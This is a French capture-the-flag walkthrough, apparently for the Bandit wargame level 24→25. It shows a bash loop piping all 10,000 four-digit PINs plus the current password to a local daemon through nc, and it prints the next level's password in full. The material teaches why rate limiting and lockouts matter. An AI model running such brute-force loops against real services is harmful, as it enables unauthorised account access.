# Niveau 24 → 25 : Force brute d'un code PIN

**Difficulté :** 3/3 · **Compétence :** boucle bash, nc, grep -v

## Objectif

Un démon sur le port 30002 donne le mot de passe suivant si on lui envoie le mot de passe actuel et un code PIN à 4 chiffres. Sans se connecter 10 000 fois à la main.

## Concept

On génère toutes les combinaisons de 0000 à 9999 dans une boucle et on envoie le tout dans une seule connexion avec un pipe.

## Commandes

```bash
$ pass=$(cat /etc/bandit_pass/bandit24)
$ for i in {0000..9999}; do echo "$pass $i"; done | nc localhost 30002 | grep -v "Wrong"
```

## Raisonnement

{0000..9999} garde les zéros devant. grep -v supprime les réponses « Wrong! » : il ne reste que la réponse correcte.

## Piège

Écrire 0..9999 : on perdrait les PIN comme 0042.

## Mot de passe du niveau 25

`SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P`

## Lien avec la sécurité

La force brute est la raison d'être des limitations d'essais, des délais et du verrouillage de compte.

---

[← Niveau précédent](level-23.md) · [Sommaire](../README.md) · [Niveau suivant →](level-25.md)
